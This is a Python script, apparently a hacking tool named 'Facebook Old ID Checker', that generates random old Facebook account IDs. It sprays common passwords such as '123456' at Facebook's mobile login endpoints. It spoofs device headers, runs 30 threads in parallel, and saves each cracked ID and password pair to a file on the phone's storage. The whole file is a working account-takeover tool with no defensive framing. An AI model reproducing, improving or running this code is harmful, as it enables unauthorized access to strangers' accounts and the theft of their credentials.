import os
import sys
import time
import random
import uuid
import requests
from concurrent.futures import ThreadPoolExecutor as tred
from datetime import datetime

# ANSI color codes - Clean & Beautiful
R = '\033[1;31m'      # Red
G = '\033[1;32m'      # Green
Y = '\033[1;33m'      # Yellow
B = '\033[1;34m'      # Blue
P = '\033[1;35m'      # Purple
C = '\033[1;36m'      # Cyan
W = '\033[1;37m'      # White
reset = '\033[0m'

# Global variables
loop = 0
oks = []
start_time = time.time()

def banner():
    os.system('clear')
    print(f"""{C}
    ╔═══════════════════════════════════════════════════════════╗
    ║                                                           ║
    ║     {W}█▀▀ █▀▀ █▀▀█ █▀▀█ █▀▀ █▀▀█ █▀▀█ █▀▀{C}              ║
    ║     {W}█▀▀ █▀▀ █▄▄█ █▄▄▀ █▀▀ █▄▄█ █▄▄▀ █▀▀{C}              ║
    ║     {W}▀▀▀ ▀▀▀ ▀░░▀ ▀░▀▀ ▀▀▀ ▀░░▀ ▀░▀▀ ▀▀▀{C}              ║
    ║                                                           ║
    ║            {W}Facebook Old ID Checker {C}v2.0              ║
    ║              {W}Developer: CHARLIE{C}                      ║
    ╚═══════════════════════════════════════════════════════════╝
    {reset}""")

def line():
    print(f"{C}════════════════════════════════════════════════════════════{reset}")

def progress_bar(current, total, status="Checking"):
    """Show clean progress bar"""
    bar_len = 40
    filled_len = int(round(bar_len * current / float(total)))
    percents = round(100.0 * current / float(total), 1)
    bar = '█' * filled_len + '░' * (bar_len - filled_len)
    elapsed = int(time.time() - start_time)
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60
    timer = f"{hours:02d}:{minutes:02d}:{seconds:02d}"
    sys.stdout.write(f'\r{G}[{status}]{W} {bar} {Y}{percents}%{W} | {P}Found: {G}{len(oks)}{W} | {C}Time: {W}{timer}{reset}')
    sys.stdout.flush()

def show_result(uid, pw, year, method, status="FOUND"):
    """Show clean result"""
    if status == "FOUND":
        print(f"\r{G}✓{W} [{B}{method}{W}] {G}{uid}{W} | {C}{pw}{W} | {Y}{year}{W}                    ")
    else:
        print(f"\r{R}✗{W} [{B}{method}{W}] {R}{uid}{W} | {Y}No password found{W}                    ")

def window1():
    user_agents = [
        "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 11; Pixel 5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.131 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows Phone 10.0; Android 4.2.1; Microsoft; Lumia 950) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/46.0.2486.0 Mobile Safari/537.36 Edge/13.10586"
    ]
    return random.choice(user_agents)

def rr(a, b):
    return random.randint(a, b)

def creationyear(uid):
    if len(uid) == 15:
        if uid.startswith('1000000000'): return '2009'
        if uid.startswith('100000000'): return '2009'
        if uid.startswith('10000000'): return '2009'
        if uid.startswith(('1000000', '1000001', '1000002', '1000003', '1000004', '1000005')): return '2009'
        if uid.startswith(('1000006', '1000007', '1000008', '1000009')): return '2010'
        if uid.startswith('100001'): return '2010'
        if uid.startswith(('100002', '100003')): return '2011'
        if uid.startswith('100004'): return '2012'
        if uid.startswith(('100005', '100006')): return '2013'
        if uid.startswith(('100007', '100008')): return '2014'
        if uid.startswith('100009'): return '2015'
        if uid.startswith('10001'): return '2016'
        if uid.startswith('10002'): return '2017'
        if uid.startswith('10003'): return '2018'
        if uid.startswith('10004'): return '2019'
        if uid.startswith('10005'): return '2020'
        if uid.startswith('10006'): return '2021'
        if uid.startswith('10009'): return '2023'
        if uid.startswith(('10007', '10008')): return '2022'
        return ''
    elif len(uid) in (9, 10): return '2008'
    elif len(uid) == 8: return '2007'
    elif len(uid) == 7: return '2006'
    elif len(uid) == 14 and uid.startswith('61'): return '2024'
    else: return ''

def login_1(uid, total):
    global loop, oks
    session = requests.session()
    try:
        for pw in ('123456', '1234567', '12345678', '123456789'):
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'cpl': 'true',
                'family_device_id': str(uuid.uuid4()),
                'credentials_type': 'device_based_login_password',
                'error_detail_type': 'button_with_disabled',
                'source': 'device_based_login',
                'email': str(uid),
                'password': str(pw),
                'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                'generate_session_cookies': '1',
                'meta_inf_fbmeta': '',
                'advertiser_id': str(uuid.uuid4()),
                'currently_logged_in_userid': '0',
                'locale': 'en_US',
                'client_country_code': 'US',
                'method': 'auth.login',
                'fb_api_req_friendly_name': 'authenticate',
                'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler',
                'api_key': '882a8490361da98702bf97a021ddc14d'
            }
            headers = {
                'User-Agent': window1(),
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'graph.facebook.com',
                'X-FB-Net-HNI': '25227',
                'X-FB-SIM-HNI': '29752',
                'X-FB-Connection-Type': 'MOBILE.LTE',
                'X-Tigon-Is-Retry': 'False',
                'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;',
                'x-fb-device-group': '5120',
                'X-FB-Friendly-Name': 'ViewerReactionsMutation',
                'X-FB-Request-Analytics-Tags': 'graphservice',
                'X-FB-HTTP-Engine': 'Liger',
                'X-FB-Client-IP': 'True',
                'X-FB-Server-Cluster': 'True',
                'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62'
            }
            res = session.post('https://b-graph.facebook.com/auth/login', data=data, headers=headers, allow_redirects=False).json()
            if 'session_key' in res:
                show_result(uid, pw, creationyear(uid), "M1", "FOUND")
                with open('/sdcard/CHARLIE-FOUND.txt', 'a') as f:
                    f.write(f"{uid}|{pw}|{creationyear(uid)}\n")
                oks.append(uid)
                break
            elif 'www.facebook.com' in res.get('error', {}).get('message', ''):
                show_result(uid, pw, creationyear(uid), "M1", "FOUND")
                with open('/sdcard/CHARLIE-FOUND.txt', 'a') as f:
                    f.write(f"{uid}|{pw}|{creationyear(uid)}\n")
                oks.append(uid)
                break
        loop += 1
        progress_bar(loop, total)
    except Exception:
        time.sleep(2)

def login_2(uid, total):
    global loop, oks
    try:
        for pw in ('123456', '123123', '1234567', '12345678', '123456789'):
            with requests.Session() as session:
                headers = {
                    'x-fb-connection-bandwidth': str(rr(20000000, 29999999)),
                    'x-fb-sim-hni': str(rr(20000, 40000)),
                    'x-fb-net-hni': str(rr(20000, 40000)),
                    'x-fb-connection-quality': 'EXCELLENT',
                    'x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA',
                    'user-agent': window1(),
                    'content-type': 'application/x-www-form-urlencoded',
                    'x-fb-http-engine': 'Liger'
                }
                url = f"https://b-api.facebook.com/method/auth.login?format=json&email={str(uid)}&password={str(pw)}&credentials_type=device_based_login_password&generate_session_cookies=1&error_detail_type=button_with_disabled&source=device_based_login&meta_inf_fbmeta=%20¤tly_logged_in_userid=0&method=GET&locale=en_US&client_country_code=US&fb_api_caller_class=com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler&access_token=350685531728|62f8ce9f74b12f84c123cc23437a4a32&fb_api_req_friendly_name=authenticate&cpl=true"
                po = session.get(url, headers=headers).json()
                if 'session_key' in str(po):
                    show_result(uid, pw, creationyear(uid), "M2", "FOUND")
                    with open('/sdcard/CHARLIE-FOUND.txt', 'a') as f:
                        f.write(f"{uid}|{pw}|{creationyear(uid)}\n")
                    oks.append(uid)
                    break
                elif 'session_key' in po:
                    show_result(uid, pw, creationyear(uid), "M2", "FOUND")
                    with open('/sdcard/CHARLIE-FOUND.txt', 'a') as f:
                        f.write(f"{uid}|{pw}|{creationyear(uid)}\n")
                    oks.append(uid)
                    break
        loop += 1
        progress_bar(loop, total)
    except Exception:
        pass

def old_One():
    banner()
    print(f"    {P}Series: {W}2010-2014 {P}| {C}Method: All{R}")
    line()
    ask = input(f"    {Y}Select Range {W}(1-4): {G}")
    line()
    banner()
    print(f"    {P}Enter how many IDs to check:")
    limit = input(f"    {Y}→ {W}")
    line()
    
    star = '10000'
    users = []
    for _ in range(int(limit)):
        data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
        users.append(data)
    
    print(f"    {C}Method 1 {W}or {C}Method 2")
    meth = input(f"    {Y}Choice (1/2): {W}").strip()
    meth = 'A' if meth == '1' else 'B'
    
    with tred(max_workers=30) as pool:
        banner()
        print(f"    {G}➜ {W}Total IDs: {G}{limit}")
        print(f"    {C}➜ {W}Method: {G}{meth}")
        print(f"    {P}➜ {W}Found: {G}0{W} so far")
        line()
        
        for mal in users:
            uid = star + mal
            if meth == 'A':
                pool.submit(login_1, uid, int(limit))
            else:
                pool.submit(login_2, uid, int(limit))
    
    # Show final summary
    print("\n")
    line()
    print(f"    {G}✓ {W}Completed! {C}Found {G}{len(oks)}{W} accounts")
    print(f"    {P}📁 {W}Saved in: {C}/sdcard/CHARLIE-FOUND.txt")
    line()
    input(f"\n    {Y}Press Enter to continue...{W}")

def old_Tow():
    banner()
    print(f"    {P}Series: {W}100003/4 {P}| {C}Method: All")
    line()
    print(f"    {Y}How many IDs to generate?")
    limit = input(f"    {Y}→ {W}")
    line()
    
    users = []
    prefixes = ['100003', '100004']
    for _ in range(int(limit)):
        prefix = random.choice(prefixes)
        suffix = ''.join(random.choices('0123456789', k=9))
        users.append(prefix + suffix)
    
    print(f"    {C}Method 1 {W}or {C}Method 2")
    meth = input(f"    {Y}Choice (1/2): {W}").strip()
    meth = 'A' if meth == '1' else 'B'
    
    with tred(max_workers=30) as pool:
        banner()
        print(f"    {G}➜ {W}Total IDs: {G}{limit}")
        print(f"    {C}➜ {W}Method: {G}{meth}")
        print(f"    {P}➜ {W}Found: {G}0{W} so far")
        line()
        
        for uid in users:
            if meth == 'A':
                pool.submit(login_1, uid, int(limit))
            else:
                pool.submit(login_2, uid, int(limit))
    
    print("\n")
    line()
    print(f"    {G}✓ {W}Completed! {C}Found {G}{len(oks)}{W} accounts")
    print(f"    {P}📁 {W}Saved in: {C}/sdcard/CHARLIE-FOUND.txt")
    line()
    input(f"\n    {Y}Press Enter to continue...{W}")

def old_Tree():
    banner()
    print(f"    {P}Series: {W}2009 {P}| {C}Method: All")
    line()
    print(f"    {Y}How many IDs to generate?")
    limit = input(f"    {Y}→ {W}")
    line()
    
    users = []
    prefix = '1000004'
    for _ in range(int(limit)):
        suffix = ''.join(random.choices('0123456789', k=8))
        users.append(prefix + suffix)
    
    print(f"    {C}Method 1 {W}or {C}Method 2")
    meth = input(f"    {Y}Choice (1/2): {W}").strip()
    meth = 'A' if meth == '1' else 'B'
    
    with tred(max_workers=30) as pool:
        banner()
        print(f"    {G}➜ {W}Total IDs: {G}{limit}")
        print(f"    {C}➜ {W}Method: {G}{meth}")
        print(f"    {P}➜ {W}Found: {G}0{W} so far")
        line()
        
        for uid in users:
            if meth == 'A':
                pool.submit(login_1, uid, int(limit))
            else:
                pool.submit(login_2, uid, int(limit))
    
    print("\n")
    line()
    print(f"    {G}✓ {W}Completed! {C}Found {G}{len(oks)}{W} accounts")
    print(f"    {P}📁 {W}Saved in: {C}/sdcard/CHARLIE-FOUND.txt")
    line()
    input(f"\n    {Y}Press Enter to continue...{W}")

def main_menu():
    while True:
        banner()
        print(f"    {Y}[1]{W} → All Series (2010-2014)")
        print(f"    {Y}[2]{W} → 100003/4 Series")
        print(f"    {Y}[3]{W} → 2009 Series")
        print(f"    {Y}[4]{W} → Exit")
        line()
        choice = input(f"    {C}Select option: {W}")
        
        if choice == '1':
            old_One()
        elif choice == '2':
            old_Tow()
        elif choice == '3':
            old_Tree()
        elif choice == '4':
            banner()
            print(f"\n    {G}Thank you for using CHARLIE Tool!{W}\n")
            sys.exit()
        else:
            print(f"\n    {R}Invalid option! Try again.{W}")
            time.sleep(1)

if __name__ == '__main__':
    try:
        main_menu()
    except KeyboardInterrupt:
        print(f"\n\n    {Y}Exiting...{W}\n")
        sys.exit()
